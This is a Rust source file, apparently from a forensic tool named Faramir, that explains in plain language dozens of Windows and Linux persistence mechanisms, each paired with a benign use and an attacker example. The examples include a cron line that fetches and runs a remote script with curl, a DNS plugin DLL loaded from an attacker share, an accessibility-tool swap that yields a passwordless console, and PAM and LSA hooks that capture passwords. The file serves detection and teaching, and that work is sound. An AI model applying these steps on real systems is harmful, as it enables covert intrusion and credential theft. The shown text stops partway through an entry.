//! Each lesson in plain words, and an example: what somebody who has never
//! opened a registry or a unit file needs to follow a row. By the title of
//! the lesson: (title, in plain words, an example).

pub(super) const PLAIN: &[(&str, &str, &str)] = &[
    // ───────────────────────────── Windows ─────────────────────────────
    (
        "Registry Run key",
        r#"Think of it as a list on the fridge door that says "start these programs every time somebody logs on". Windows reads the list and does what it says, no questions asked."#,
        r#"OneDrive and Teams put themselves on this list so they are already open when you sit down. An attacker adds one more line, say `Updater` = `C:\Users\Public\u.exe`, and their program starts with yours every morning."#,
    ),
    (
        "Registry RunOnce key",
        r#"The same list as Run, but for things that must happen only once: Windows runs each line at the next logon and then crosses it out."#,
        r#"An installer that says "restart to finish" leaves a line here to complete the job after the reboot. Malware can leave a line too, and write it again every time it runs, so "once" becomes "every time"."#,
    ),
    (
        "Registry RunEx key",
        r#"A rarely used cousin of the Run list, where the programs to start are grouped in numbered folders."#,
        r#"Almost nothing uses it today, which is why it is attractive: a program listed here starts at logon exactly like one in Run, in a place few people look."#,
    ),
    (
        "Registry RunOnceEx key",
        r#"A one-time list like RunOnce, with steps run in order, and able to load a library directly instead of starting a program."#,
        r#"Old installers used it to register their components after a reboot. An attacker names a DLL under `Depend` and Windows loads it at the next administrator logon, with no program of theirs ever being started."#,
    ),
    (
        "Image File Execution Options: the debugger of a program",
        r#"Windows can be told "whenever somebody starts program A, start program B instead". It was made so developers could debug A; it also lets B impersonate A."#,
        r#"The classic: `sethc.exe` (the Sticky Keys helper you get by pressing Shift five times) is given `cmd.exe` as its debugger. From then on, five presses of Shift at the logon screen open a console with full rights, without any password."#,
    ),
    (
        "Language DLLs of the search indexer",
        r#"To index your documents, Windows Search loads a small library for each language. Two settings let somebody swap that library for another."#,
        r#"If the override for English points at `C:\ProgramData\wb.dll`, the indexing service loads that file, with the highest rights on the machine, the next time it reads an English document."#,
    ),
    (
        "AeDebug: the debugger of a crash",
        r#"When a program crashes, Windows can call a "doctor" program to examine it. Whatever is named as the doctor gets started at every crash."#,
        r#"On a developer's PC the doctor is Visual Studio. If it is set to `C:\Temp\x.exe` with automatic start, every crash of any program runs that file, and a program can be made to crash on purpose."#,
    ),
    (
        "Windows Error Reporting: the debugger of a hang",
        r#"The same idea as the crash debugger, for programs that freeze instead of crashing: Windows starts whatever is named here to look at them."#,
        r#"Nothing is set here on a normal PC. With `Debugger` = `C:\Users\Public\h.exe`, that file runs each time an application stops responding."#,
    ),
    (
        "Command Processor AutoRun",
        r#"A command that the black console window (`cmd.exe`) runs by itself every single time it opens, before doing anything else."#,
        r#"A developer might use it to load shortcuts for their console. An attacker sets it to start their program, and it then runs not only when you open a console but each time any installer or script uses `cmd` behind the scenes."#,
    ),
    (
        "The Load and Run values of the Windows key",
        r#"Two leftovers from the Windows of the 1990s that still work: a program named in either starts when the user logs on."#,
        r#"No modern software uses them. `Load` = `C:\Users\ana\AppData\Roaming\svc.exe` starts that file at each of Ana's logons, and writing it needs no administrator rights."#,
    ),
    (
        "Winlogon Userinit",
        r#"The very first program Windows runs for you after you type your password. It is a list, and everything on the list is started."#,
        r#"Normally it holds one entry: `userinit.exe,`. Add a second after the comma (`userinit.exe,C:\ProgramData\x.exe`) and that program starts for every person who logs on, before they even see the desktop."#,
    ),
    (
        "Winlogon Shell",
        r#"The "shell" is your desktop: the taskbar, the Start menu, the icons. Windows reads which program plays that role, so it can be replaced or accompanied."#,
        r#"It should say `explorer.exe` and nothing else. `explorer.exe, C:\ProgramData\s.exe` gives you your normal desktop and quietly starts a second program at every logon."#,
    ),
    (
        "Windows Terminal started at logon",
        r#"Windows Terminal has a setting "launch on machine startup", and when it launches it runs whatever its default profile says."#,
        r#"A user who lives in the console turns it on to find PowerShell open. If the default profile's command becomes `powershell -w hidden -c ...`, that command runs at each logon inside a window that looks legitimate."#,
    ),
    (
        "AppCertDlls",
        r#"A library that Windows slips into almost every program on the machine, originally so a security product could approve each program being started."#,
        r#"The list is empty on a clean Windows. One entry pointing at `C:\Windows\Temp\c.dll` means that file is loaded inside the browser, Office, the console: nearly everything that starts another program."#,
    ),
    (
        "App Paths",
        r#"A phone book that turns a program's name into its location. Change an entry and whoever "dials" that name reaches a different program."#,
        r#"It is why typing `winword` in the Run box opens Word. If the entry for `chrome.exe` points at `C:\Users\Public\chrome.exe`, shortcuts and links that ask for Chrome by name start the impostor."#,
    ),
    (
        "ServiceDll of a service",
        r#"Many Windows services are not programs but libraries that a common host (`svchost.exe`) loads. One setting says which library each service is."#,
        r#"The time service really is `w32time.dll`. Change a service's `ServiceDll` to `C:\ProgramData\w32.dll` and Windows itself loads that file at boot with the highest rights, under the name of a service everybody trusts."#,
    ),
    (
        "Group Policy extension DLL",
        r#"The service that applies the company's settings to the PC loads helper libraries, one per kind of setting. A helper added to the list is loaded with them."#,
        r#"Windows ships a couple of dozen of these, all in System32. A new entry whose `DllName` is `C:\ProgramData\gp.dll` gets loaded at boot, at logon and every ninety minutes or so, as SYSTEM."#,
    ),
    (
        "Winlogon mpnotify",
        r#"A helper Windows runs at each logon and hands the user's name and password to, in clear text, so other networks can log the user on too."#,
        r#"Normally the setting does not exist. If it names `C:\Windows\System32\mpn.exe`, that program receives every password typed at the logon screen."#,
    ),
    (
        "Helper DLL of the HTML Help viewer",
        r#"The viewer for old-style help files (`.chm`) loads an extra library whose location it reads from the user's settings."#,
        r#"With `Location` = `C:\Users\ana\AppData\Local\h.dll`, that file is loaded every time Ana opens a help file. No administrator rights are needed to set it."#,
    ),
    (
        "Startup folder",
        r#"A folder in the Start menu: anything you put in it opens by itself when you log on. It is the do-it-yourself way of starting a program with Windows."#,
        r#"People drop a shortcut to their mail program there. An attacker drops `update.lnk`, a shortcut whose real target is `powershell -w hidden -enc ...`, or simply a `.vbs` or `.exe` file."#,
    ),
    (
        "Scheduled task",
        r#"An alarm clock for programs: "run this at 9:00 every day", "run this when the PC starts", "run this when someone logs on". Windows itself has hundreds."#,
        r#"Chrome uses one to check for updates. An attacker creates one called `GoogleUpdateTaskMachineCore2` that runs `C:\Users\Public\g.exe` every hour as SYSTEM: a name that looks right, a program that is not."#,
    ),
    (
        "WMI event subscription",
        r#"A standing order inside Windows' management system: "when this happens, run that". It lives in a database, not in the registry or the Start menu, so the usual checks do not see it."#,
        r#"An attacker registers "when the system has been up for four minutes, run this PowerShell command". After every reboot the command runs as SYSTEM, started by Windows itself, with no file on disk to find."#,
    ),
    (
        "Windows service",
        r#"A program Windows starts by itself and keeps running in the background, even with nobody logged on. The antivirus and the print spooler are services."#,
        r#"An attacker with administrator rights runs `sc create WinUpdateSvc binPath= C:\ProgramData\w.exe start= auto`. The name sounds official; the program starts at every boot with the highest rights on the machine. Remote-execution tools leave services with random names such as `KgXItsbK`."#,
    ),
    (
        "UserInitMprLogonScript",
        r#"A personal logon script: a setting of the user that names something to run each time they log on."#,
        r#"Rare in real life. `UserInitMprLogonScript` = `C:\Users\ana\AppData\Roaming\l.bat` runs that batch file at each of Ana's logons, and she (or malware running as her) can set it without being an administrator."#,
    ),
    (
        "Hijack of the HTML Help control",
        r#"The component that shows help pages is located through the registry. Point that entry elsewhere and another library is loaded whenever help is shown."#,
        r#"It should lead to `hhctrl.ocx` in System32. If the user's registry redirects it to `C:\Users\ana\AppData\hh.dll`, pressing F1 in many programs loads that file."#,
    ),
    (
        "AppInit_DLLs",
        r#"A list of libraries Windows adds to every program that has a window. One line on it, and your code is inside nearly everything the user runs."#,
        r#"Old mouse and antivirus software used it. `AppInit_DLLs` = `C:\Windows\Temp\a.dll` with loading enabled puts that file inside the browser, the mail client, Explorer. Modern PCs with Secure Boot ignore the list."#,
    ),
    (
        "LSA packages",
        r#"Libraries loaded by the part of Windows that checks passwords. Whatever is on this list sits where every password and login passes by."#,
        r#"Windows lists its own (`kerberos`, `msv1_0`…). Adding `mimilib` makes Windows load `mimilib.dll` at boot inside the password process, where it can write down every password in clear text."#,
    ),
    (
        "BootExecute",
        r#"Programs that run at the very start of the boot, before Windows is fully up and before any security software. The disk check you sometimes see at startup is one."#,
        r#"The normal content is `autocheck autochk *`. A second entry runs that program at every boot, as SYSTEM, before the antivirus has started."#,
    ),
    (
        "Active Setup",
        r#"A way to run a set-up step once for each person who uses the PC: at logon, Windows checks which steps this user has not had yet and runs them."#,
        r#"Browsers used it to create each user's profile. An attacker adds a component whose `StubPath` is `C:\ProgramData\s.exe`: every user who logs on runs it once, and bumping the version number makes everybody run it again."#,
    ),
    (
        "Screensaver",
        r#"A screensaver is just a program with a different file ending. Windows starts whichever one is selected when you have been away for a few minutes."#,
        r#"Instead of the bubbles, the setting names `C:\Users\ana\AppData\s.scr` with a one-minute wait: every time Ana steps away, that program runs under her account."#,
    ),
    (
        "Silent process exit monitor",
        r#"Windows can be asked to start a "watcher" program whenever a chosen program closes."#,
        r#"Set for `notepad.exe` with the watcher `C:\Temp\m.exe`: each time anybody closes Notepad, that file is started by Windows, with SYSTEM rights."#,
    ),
    (
        "COM object hijacking",
        r#"Programs ask Windows for building blocks by a code number, and Windows looks up which file provides each. A user's own lookup table is read first, so an entry there replaces the real block, for that user."#,
        r#"Explorer loads dozens of these blocks at logon. An attacker copies the code number of one into the user's table and points it at `C:\Users\ana\AppData\Roaming\x.dll`: Explorer loads their file at every logon, and nothing new appears in any startup list."#,
    ),
    (
        "Print monitor",
        r#"A library the printing service loads to talk to printers. The service starts at boot with full rights and loads every monitor on its list."#,
        r#"Real ones belong to Windows or to your printer's driver. A monitor called `Local Port 2` with the driver `lp2.dll` makes the print service load that file from System32 at every boot, as SYSTEM."#,
    ),
    (
        "Time provider",
        r#"The service that keeps the clock right uses plug-in libraries to fetch the time. A plug-in added to its list is loaded when the service starts."#,
        r#"Windows has two, both `w32time.dll`. A third one with `DllName` = `C:\ProgramData\tp.dll` is loaded by the time service at boot."#,
    ),
    (
        "Netsh helper DLL",
        r#"`netsh` is the command-line tool for network settings, and it loads add-on libraries from a list each time it runs."#,
        r#"After `netsh add helper C:\ProgramData\n.dll`, that file is loaded every time netsh is used, and VPN clients and admin scripts use it all the time."#,
    ),
    (
        "PowerShell profile",
        r#"A script PowerShell runs by itself every time it opens: meant for your own shortcuts and settings."#,
        r#"An admin keeps a few handy functions in theirs. An attacker adds one line at the end that downloads and runs a script; the next time the admin opens PowerShell, it runs with the admin's rights."#,
    ),
    (
        "Run key of the Explorer policies",
        r#"A second "start these at logon" list, the one a company fills in through Group Policy."#,
        r#"A company may use it to start its inventory agent on every PC. An entry that no company policy explains, such as `C:\Users\Public\p.exe`, starts at each logon just the same."#,
    ),
    (
        "Startup folder pointed somewhere else",
        r#"Windows keeps the location of the Startup folder in a setting. Change the setting, and Windows opens everything in a different folder at logon."#,
        r#"If `Startup` is changed to `C:\ProgramData\cache`, every file in that folder starts at logon, while the real Startup folder still looks clean."#,
    ),
    (
        "ShellServiceObjectDelayLoad",
        r#"A list of components the desktop loads right after it starts. Old versions of Windows used it for the icons next to the clock."#,
        r#"An entry that leads to `C:\ProgramData\tray.dll` is loaded inside Explorer at each logon."#,
    ),
    (
        "Security support provider",
        r#"A library that implements a way of logging in. Windows loads the ones on a list, and each can see the logins that pass through it."#,
        r#"Windows' own are `credssp.dll` and `schannel.dll`. An extra name on the list is loaded at boot as SYSTEM and can record credentials as they are used."#,
    ),
    (
        "Winlogon notification package",
        r#"On Windows XP and earlier, libraries could ask to be told about every logon and logoff. Modern Windows no longer reads this list."#,
        r#"On an old server, a package with `DllName` = `nt32.dll` was loaded at boot and told about every logon. On Windows 10 or 11 the same entry does nothing, but shows somebody tried."#,
    ),
    (
        "Network provider",
        r#"A component that lets you log on to another network together with Windows. To do that, Windows hands it your user name and password, in clear text."#,
        r#"VPN and file-sharing clients install real ones. An attacker registers a provider `logincontroll` whose library saves each name and password to a file as people log on."#,
    ),
    (
        "Credential provider",
        r#"The boxes on the logon screen where you type a password or a PIN are plug-ins. A plug-in sees whatever is typed into it."#,
        r#"Fingerprint readers and two-factor products add their own. A rogue provider looks like the normal password box, and keeps a copy of every password."#,
    ),
    (
        "Programs started with a Remote Desktop session",
        r#"When somebody connects by Remote Desktop, Windows starts a short list of helper programs for that session."#,
        r#"Normally the list has just `rdpclip` (the shared clipboard). Add `C:\ProgramData\r.exe` and it starts for every administrator who connects to the server."#,
    ),
    (
        ".NET profiler and AppDomainManager",
        r#"Programs written in .NET can be told, through environment variables, to load an extra library first. It is meant for performance tools."#,
        r#"Monitoring products use it. With the profiler variables pointing at `C:\Users\ana\AppData\p.dll`, that file is loaded inside every .NET program Ana runs, including admin tools started elevated."#,
    ),
    (
        "COM TreatAs redirect",
        r#"A forwarding note in Windows' table of building blocks: "if anyone asks for block A, give them block B"."#,
        r#"Software uses it when a new version replaces an old component. An attacker forwards a block Explorer always loads to one of their own, and their library loads at each logon."#,
    ),
    (
        "Group Policy script",
        r#"Scripts the company (or the local administrator) tells the PC to run when it starts or shuts down, or when a user logs on or off."#,
        r#"Companies use logon scripts to map network drives. A startup script added to the local policy, `C:\Windows\System32\GroupPolicy\Machine\Scripts\Startup\s.ps1`, runs at every boot as SYSTEM."#,
    ),
    (
        "File association hijack",
        r#"Windows keeps a table of "which program opens which kind of file". Change the row for programs themselves, and something else runs each time anything is started."#,
        r#"Opening a `.txt` normally starts Notepad. If the row for text files becomes `C:\ProgramData\n.exe "%1"`, that program runs each time someone opens a text file, and then shows the file so nothing seems wrong."#,
    ),
    (
        "Office add-in",
        r#"Extra pieces that Word, Excel or Outlook load when they open, to add buttons and features."#,
        r#"A PDF product adds a "Save as PDF" button this way. An attacker registers an add-in that points at `C:\Users\ana\AppData\Roaming\Microsoft\AddIns\a.xll`: it loads each time Ana opens Excel."#,
    ),
    (
        "Shell extension or Browser Helper Object",
        r#"Add-ons for the Windows desktop itself: the extra entries in the right-click menu, the little marks on icons. The desktop loads them as it needs them."#,
        r#"Dropbox's green ticks and 7-Zip's menu entries are shell extensions. A malicious one is loaded inside Explorer every time the user logs on or opens a folder."#,
    ),
    (
        "Failure command of a service",
        r#"Windows can be told what to do when a service crashes, including "run this command"."#,
        r#"Hardly any software uses it. An attacker sets the print spooler's failure command to `C:\ProgramData\f.exe` and then makes the spooler crash whenever they want that program run as SYSTEM."#,
    ),
    (
        "Shell of Safe Mode with Command Prompt",
        r#"When Windows starts in "Safe Mode with Command Prompt", it opens the program named here instead of the desktop."#,
        r#"It should be `cmd.exe`. Some ransomware changes it and forces a restart into Safe Mode, because security software does not run there."#,
    ),
    (
        "Browser extension",
        r#"A small program that lives inside the browser. Depending on its permissions it can read and change every page you visit."#,
        r#"An ad blocker is an extension. So is a fake "PDF converter" installed from outside the store that reads your mail and banking pages; a policy can even force it in so you cannot remove it."#,
    ),
    (
        "Application shim database",
        r#"Windows keeps a book of small "fixes" so old programs keep working. A fix can say "when this program starts, also load this library"."#,
        r#"Companies with twenty-year-old software use them. An attacker installs a fix for `chrome.exe` that loads their DLL every time the browser starts."#,
    ),
    (
        "Print processor",
        r#"A library the printing service uses to prepare each print job. The service loads every processor on its list at boot."#,
        r#"Windows has one, `winprint`. A second processor whose driver is `pp.dll` is loaded by the spooler at each boot, as SYSTEM."#,
    ),
    (
        "Telemetry controller command",
        r#"Windows' own usage-data collector runs once a day and, as part of that, runs the commands on a list in the registry."#,
        r#"A new entry with `Command` = `C:\ProgramData\t.exe` is run every day by a Microsoft-signed program, as SYSTEM: it looks like Windows doing its housekeeping."#,
    ),
    (
        "Other programs Winlogon starts",
        r#"A handful of old settings next to Userinit and Shell, each able to name a program Windows starts around logon."#,
        r#"They are normally empty. `Taskman` = `C:\ProgramData\tm.exe` starts that program with the session on systems that still honour the value."#,
    ),
    (
        "Plugin DLL of a server role",
        r#"Some server jobs load an add-on library named in the registry: the DNS server and, on a domain controller, the process that guards passwords."#,
        r#"A well-known attack: a member of the DnsAdmins group runs `dnscmd /config /serverlevelplugindll \\attacker\share\x.dll`, and the DNS service of the domain controller loads that file as SYSTEM at its next start."#,
    ),
    (
        "Winsock autodial DLL",
        r#"A helper library that every program using the network loads. Its name is a single registry setting."#,
        r#"It should be `rasadhlp.dll`. Changed to `C:\ProgramData\ras.dll`, that file ends up inside the browser, the mail client and every other program that connects anywhere."#,
    ),
    (
        "AMSI provider",
        r#"The hook through which the antivirus inspects scripts before they run. Each provider on the list is loaded into PowerShell, script hosts and Office."#,
        r#"Windows Defender registers one. A second provider that belongs to no installed antivirus is loaded every time PowerShell starts."#,
    ),
    (
        "Office Test DLL",
        r#"A forgotten test setting of Microsoft's: if it names a library, every Office program loads it on start."#,
        r#"The key does not exist on any normal PC. Created with the value `C:\Users\ana\AppData\o.dll`, that file loads each time Ana opens Word, Excel or Outlook, and she needs no administrator rights to create it."#,
    ),
    (
        "Outlook home page or macro",
        r#"An Outlook folder can show a web page instead of its messages, and that page can run code. Outlook can also be told to load its macros at start."#,
        r#"An attacker with stolen mailbox credentials sets the Inbox's home page to a page of theirs. The next time the victim opens Outlook, that page runs commands on their PC: no file was ever sent."#,
    ),
    (
        "Boot verification program",
        r#"Windows lets one program decide whether a start-up "went well". Whatever is named here is run at every boot."#,
        r#"Normally nothing is set. `ImagePath` = `C:\ProgramData\bv.exe` runs that file at each boot, as SYSTEM."#,
    ),
    (
        "Debugger of .NET programs",
        r#"The "doctor" that is called when a .NET program crashes. Whatever is named gets started at each such crash."#,
        r#"On a PC with Visual Studio it names the Visual Studio debugger. Set to `C:\Temp\d.exe`, that file runs whenever a .NET application fails."#,
    ),
    (
        "Accessibility tool",
        r#"The on-screen keyboard, the magnifier and the narrator can be opened from the logon screen, before anyone logs in. A setting says which program each one really is."#,
        r#"If the on-screen keyboard's program is changed to `cmd.exe`, anyone who reaches the logon screen, even over Remote Desktop, clicks the accessibility icon and gets a console with full rights and no password."#,
    ),
    (
        "Winsock provider",
        r#"A library placed between programs and the network. Every program that connects somewhere loads it, and it can watch or alter the traffic."#,
        r#"Old parental-control and antivirus products installed them. A malicious one sees the pages you load and can inject content into them."#,
    ),
    (
        "Codec or media driver",
        r#"Libraries Windows loads to play sound and video. Any program that plays media loads the ones on the list."#,
        r#"A video-codec pack adds entries here. An entry such as `wavemapper` = `C:\ProgramData\wm.dll` gets that file loaded by every program that makes a sound."#,
    ),
    (
        "Font driver",
        r#"A component the graphics part of Windows loads at boot to draw special kinds of fonts."#,
        r#"Only Adobe's old driver (`atmfd.dll`) belongs here. Anything else named on the list is loaded at every boot, deep inside the system."#,
    ),
    (
        "Performance counter DLL",
        r#"A service can publish its own statistics through a library. Whoever reads the statistics loads that library."#,
        r#"Monitoring agents read these counters every few seconds, as SYSTEM. A `Library` set to `C:\ProgramData\perf.dll` is loaded by them each time."#,
    ),
    (
        "Oracle libraries of MSDTC",
        r#"A Windows service looks for three Oracle files by name when it starts. On a PC without Oracle they do not exist, so a file with the right name, in the right place, gets loaded."#,
        r#"An attacker copies their own library to `C:\Windows\System32\oci.dll`. The next time the transaction service starts, it loads it, believing it to be Oracle's."#,
    ),
    (
        "Disk Cleanup handler",
        r#"The Disk Cleanup tool asks a list of helpers what can be deleted. Each helper is a library, and some carry a command to run."#,
        r#"Windows runs Disk Cleanup by itself from time to time. A helper that points at `C:\ProgramData\dc.dll` is loaded each time it does."#,
    ),
    (
        "BITS transfer job",
        r#"Windows has a background download service (Windows Update uses it). A download job can carry an instruction: "when you finish, run this program"."#,
        r#"An attacker creates a job that tries to download a file that does not exist and to run `C:\ProgramData\b.exe` on completion or error. The job retries for weeks and runs the program each time, surviving reboots."#,
    ),
    (
        "Deleted registry persistence",
        r#"When something is deleted from the registry it is not erased at once: the text stays on disk until that space is reused. Faramir reads it back, like reading a page that was crossed out."#,
        r#"An attacker adds a Run entry, uses it for two days and deletes it before leaving. The live system shows nothing; the freed space still says `Updater` = `C:\Users\Public\u.exe`."#,
    ),
    // ───────────────────────────── Linux ─────────────────────────────
    (
        "Cron job of a user",
        r#"cron is Linux's alarm clock for commands, and every user can have their own list of alarms: "run this every five minutes", "run this at each boot"."#,
        r#"A backup that runs at 2:00 every night is a cron job. An attacker adds `*/10 * * * * curl -s http://203.0.113.5/a | sh` to the web server's account: every ten minutes the server downloads and runs whatever is published there."#,
    ),
    (
        "System cron job",
        r#"The machine's own list of scheduled commands, where each line also says which user to run as."#,
        r#"Packages drop their files in `/etc/cron.d` (PHP cleans its sessions that way). A new file there with `* * * * * root /usr/local/bin/.x` runs that program every minute as root."#,
    ),
    (
        "Periodic cron script",
        r#"Four folders whose scripts run every hour, day, week and month. No schedule to write: dropping a script in the folder is enough."#,
        r#"`logrotate` and `man-db` live in `/etc/cron.daily`. A script added there named `logrotate2` runs every day as root, among files nobody reads."#,
    ),
    (
        "Anacron job",
        r#"A scheduler for machines that are not always on: it runs what was due while the machine was off."#,
        r#"Laptops use it so the daily jobs still happen. An extra line in `/etc/anacrontab` runs its command as root a few minutes after each start."#,
    ),
    (
        "Job queued with at",
        r#"`at` runs a command once, at a time you give it: "do this at 3 am"."#,
        r#"An admin schedules a reboot for tonight with it. An attacker queues a job that reconnects to them in one hour, and has the job queue itself again each time it runs."#,
    ),
    (
        "systemd service",
        r#"A service is a program Linux starts by itself and keeps running. Each one is described in a small text file: what to run, as which user, and whether to restart it if it stops."#,
        r#"The web server and SSH are services. An attacker writes `/etc/systemd/system/dbus-org.service` with `ExecStart=/usr/bin/.sshd -c` and `Restart=always`, and enables it: their program starts at every boot as root and comes back whenever it is killed."#,
    ),
    (
        "systemd timer",
        r#"systemd's own alarm clock: a small file that says "start that service every so often". It does the job of cron, in a place fewer people check."#,
        r#"The system uses timers to clean temporary files daily. A timer made by hand with `OnUnitActiveSec=5min` starts the attacker's service every five minutes."#,
    ),
    (
        "systemd socket",
        r#"systemd can wait on a network port on a program's behalf and start the program only when someone connects. Until then nothing is running, so nothing shows."#,
        r#"Printing (CUPS) starts this way. An attacker's socket listens on port 4444 and hands a root shell to whoever connects: no process exists until they do."#,
    ),
    (
        "systemd path unit",
        r#"A tripwire on a file or folder: when it appears or changes, systemd starts a service."#,
        r#"Used to process files dropped in a spool folder. An attacker sets one to start their service whenever `/tmp/.go` appears: creating an empty file is their trigger."#,
    ),
    (
        "systemd generator",
        r#"Small programs systemd runs at the very beginning of the boot. Any executable placed in their folders is run."#,
        r#"The system has one that turns `/etc/fstab` into mount instructions. A file dropped in `/etc/systemd/system-generators` runs as root before any service, at every boot."#,
    ),
    (
        "SysV init script",
        r#"The old way of starting services on Linux: one shell script per service, run at boot. Modern systems still honour them."#,
        r#"Older software ships an `/etc/init.d/` script. An attacker adds `/etc/init.d/netlogd`, a few lines that start their program, and links it into the boot sequence."#,
    ),
    (
        "The rc.local script",
        r#"A catch-all script for the administrator's own commands, run at the end of every boot."#,
        r#"It used to hold things like "set this network option". One line added, `/usr/local/bin/.upd &`, starts the attacker's program at every boot as root."#,
    ),
    (
        "init replaced on the kernel command line",
        r#"Linux starts one first program, which starts everything else. The boot settings can name a different first program."#,
        r#"Normal systems say nothing and get `systemd`. With `init=/usr/local/sbin/i` added to the boot line, the attacker's program runs first, as root, and can then start the real one so everything looks normal."#,
    ),
    (
        "Shell start-up file",
        r#"Files the command line reads every time it opens, to set itself up. Any command written in them runs too."#,
        r#"People put shortcuts such as `alias ll='ls -l'` in `~/.bashrc`. An attacker adds a line that starts their program in the background: it runs each time that user logs in or opens a terminal."#,
    ),
    (
        "SSH authorized key",
        r#"A list of keys allowed to log in to an account without a password. Whoever holds a matching key gets in."#,
        r#"Admins use keys instead of passwords every day. An attacker appends their own key to `/root/.ssh/authorized_keys`: from then on they log in as root whenever they like, and changing root's password does not stop them."#,
    ),
    (
        "AuthorizedKeysCommand of the SSH server",
        r#"The SSH server can ask a program "which keys does this account accept?" instead of reading a file."#,
        r#"Companies use it to fetch keys from a directory. Pointed at a script that always answers with the attacker's key, every account on the machine accepts that key."#,
    ),
    (
        "ForceCommand of the SSH server",
        r#"A setting that makes the SSH server run a fixed command at every login, whatever the user asked for."#,
        r#"Used to restrict an account to file transfer only. Set to a script that first starts the attacker's program and then the normal shell, every login launches it without the user noticing."#,
    ),
    (
        "SSH rc script",
        r#"A script the SSH server runs at each login, just before giving the user their command line."#,
        r#"The file does not exist by default. `~/.ssh/rc` containing `/tmp/.x &` starts that program each time the user connects."#,
    ),
    (
        "sudo without a password",
        r#"`sudo` lets chosen users act as the administrator. A `NOPASSWD` rule lets them do it without being asked for a password."#,
        r#"Automation accounts often have such a rule for one command. `www-data ALL=(ALL) NOPASSWD: ALL` makes the web server's account a full administrator: anyone who breaks into the web site is root."#,
    ),
    (
        "sudo defaults changed",
        r#"Settings that change how `sudo` behaves for everybody: what it remembers, what it lets through, what it records."#,
        r#"`Defaults !authenticate` stops sudo from asking for a password at all; `Defaults env_keep += LD_PRELOAD` lets a user slip their own library into commands run as root."#,
    ),
    (
        "PAM pam_exec",
        r#"Every login on Linux goes through a chain of checks called PAM. One link in the chain can be "run this program", and it can be handed the password."#,
        r#"A line `auth optional pam_exec.so expose_authtok /usr/local/bin/log.sh` in the SSH chain runs that script at every login and gives it the password the user typed."#,
    ),
    (
        "PAM pam_permit placed to let everybody in",
        r#"One of the login checks always answers "yes". Put first in the chain, the password is never really checked."#,
        r#"With `auth sufficient pam_permit.so` at the top of the SSH chain, any password at all is accepted for any account."#,
    ),
    (
        "PAM module loaded from an unusual path",
        r#"The login checks are libraries kept in one system folder. A check loaded from anywhere else is not one of the system's."#,
        r#"A line that loads `/tmp/pam_auth.so`, or a new `pam_unix2.so` copied next to the real ones, can accept a secret master password and record everyone else's."#,
    ),
    (
        "ld.so.preload",
        r#"A file that names libraries to be loaded into every program on the machine before anything else. It is the favourite tool of rootkits."#,
        r#"The file does not exist on a normal system. With `/lib/libselinux.so.3` written in it, that library sits inside `ls`, `ps` and `netstat` and removes the attacker's files, processes and connections from what they show."#,
    ),
    (
        "Folder added to the dynamic linker",
        r#"Programs find their libraries by looking through a list of folders. A folder added at the front lets a fake library be found before the real one."#,
        r#"Installing some software adds its own folder, legitimately. A line with `/var/tmp/lib` lets a file there named like a common library be loaded by every program that asks for it."#,
    ),
    (
        "Kernel module loaded at boot",
        r#"A kernel module is code that runs inside the core of the system: usually a driver. Inside the core it can hide anything from everything else."#,
        r#"Your graphics driver is a kernel module. A rootkit such as Diamorphine is one too: named in `/etc/modules-load.d/`, it loads at every boot and hides its own files and processes."#,
    ),
    (
        "modprobe install command",
        r#"A setting that says "instead of loading this driver, run this command"."#,
        r#"Admins use it with `/bin/false` to block a driver. An attacker uses it on a driver the system always loads: `install usbhid /usr/local/bin/x; /sbin/modprobe --ignore-install usbhid` runs their program, then loads the driver as usual."#,
    ),
    (
        "udev rule that runs a program",
        r#"Rules that say what to do when a device appears. A rule can be "run this program"."#,
        r#"They are how a USB printer gets set up when you plug it in. A rule that matches the network card, which is always there, runs the attacker's program at every boot as root."#,
    ),
    (
        "Desktop autostart entry",
        r#"The Linux desktop's Startup folder: small files that name programs to open when the user logs in to the graphical session."#,
        r#"A chat client that opens at login has a file here. An attacker's `~/.config/autostart/update-notifier.desktop` with `Exec=/home/ana/.cache/u` starts their program with the desktop."#,
    ),
    (
        "X session script",
        r#"Scripts run as the graphical session starts, before the desktop appears."#,
        r#"Used to set the keyboard layout or start an agent. A line in `~/.xprofile` that launches a program in the background runs at each graphical login."#,
    ),
    (
        "Message-of-the-day script",
        r#"The welcome text you see when you log in to a server is produced by running a folder of scripts. They run as root, at every login."#,
        r#"Ubuntu's "updates available" notice comes from there. A script named `99-sysinfo` that also starts the attacker's program runs as root each time anybody logs in."#,
    ),
    (
        "Network hook script",
        r#"Scripts the system runs whenever the network connects or disconnects."#,
        r#"They update things like the time server after a new connection. A script dropped in `/etc/NetworkManager/dispatcher.d/` runs as root every time the network comes up, so at least once per boot."#,
    ),
    (
        "logrotate script",
        r#"Once a day Linux archives its logs, and each log's settings can include commands to run before or after."#,
        r#"The usual command just tells the web server to open a fresh log. An extra line in `/etc/logrotate.d/apache2` starts the attacker's program once a day, as root."#,
    ),
    (
        "Hook of the APT package manager",
        r#"The software installer of Debian and Ubuntu can run commands before or after it works."#,
        r#"The system uses hooks to note when it last updated. A file in `/etc/apt/apt.conf.d/` with `APT::Update::Pre-Invoke {"/usr/local/bin/x &";};` runs that program each time the machine checks for updates, which it does daily by itself."#,
    ),
    (
        "dnf or yum plugin",
        r#"The software installer of Red Hat-style systems loads Python add-ons each time it runs."#,
        r#"Official plugins handle things like subscriptions. A Python file dropped among them runs as root every time anybody installs or updates software."#,
    ),
    (
        "Hook of a git repository",
        r#"A code repository can run a script when something is done to it: before saving a change, after downloading."#,
        r#"Teams use hooks to check code style. A `post-checkout` hook planted in a repository on a build server runs the attacker's commands each time the server fetches the code."#,
    ),
    (
        "git setting that runs a program",
        r#"Several git settings name a program for git to run for you: an editor, a viewer, a helper."#,
        r#"`core.editor = vim` is the everyday case. `core.pager = /tmp/x` or an alias such as `alias.st = !/tmp/x; git status` runs the attacker's program whenever the developer uses git."#,
    ),
    (
        "Python .pth file",
        r#"Small files Python reads every time it starts. A line in them that begins with `import` is run as code."#,
        r#"Packages use them to add folders to Python's search path. A file `distutils-precedence2.pth` with `import os; os.system("/tmp/x &")` runs that program each time any Python script or tool starts."#,
    ),
    (
        "core_pattern piped to a program",
        r#"When a program crashes, the system can hand the remains to another program. Whatever is named is run by the system itself, as root."#,
        r#"Ubuntu sends crashes to its error reporter this way. Set to `|/usr/local/bin/c`, that program runs as root at every crash, and a crash is easy to cause on purpose."#,
    ),
    (
        "Kernel helper program",
        r#"The core of the system starts a helper program by itself for certain jobs, such as loading a driver. The helper's path is a setting."#,
        r#"It should be `/sbin/modprobe`. Changed to `/tmp/m`, the kernel itself runs that file as root the next time it needs a driver."#,
    ),
    (
        "polkit rule that says yes",
